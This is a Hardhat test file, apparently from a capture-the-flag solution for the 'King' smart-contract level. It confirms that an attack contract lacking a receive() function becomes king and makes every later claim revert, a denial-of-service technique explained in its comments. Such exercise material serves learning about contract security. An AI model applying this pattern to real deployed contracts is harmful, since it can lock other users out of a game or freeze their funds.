const { expect } = require("chai");
const { ethers } = require("hardhat");

describe("Level 9 - King", function () {
  let king, attack;
  let owner, attacker, other;

  beforeEach(async function () {
    [owner, attacker, other] = await ethers.getSigners();

    const King = await ethers.getContractFactory("King");
    king = await King.deploy({ value: ethers.utils.parseEther("1") });
    await king.deployed();

    const Attack = await ethers.getContractFactory("KingAttack");
    attack = await Attack.deploy();
    await attack.deployed();
  });

  it("should become king and block anyone else from claiming", async function () {
    // claim kingship through our attack contract
    await attack.connect(attacker).claimKingship(king.address, {
      value: ethers.utils.parseEther("1"),
    });

    expect(await king._king()).to.equal(attack.address);

    // now when someone else tries to become king, it should fail
    // because King tries to transfer eth to our contract which has no receive()
    await expect(
      other.sendTransaction({
        to: king.address,
        value: ethers.utils.parseEther("2"),
      })
    ).to.be.reverted;

    // we're still king B)
    expect(await king._king()).to.equal(attack.address);
  });
});
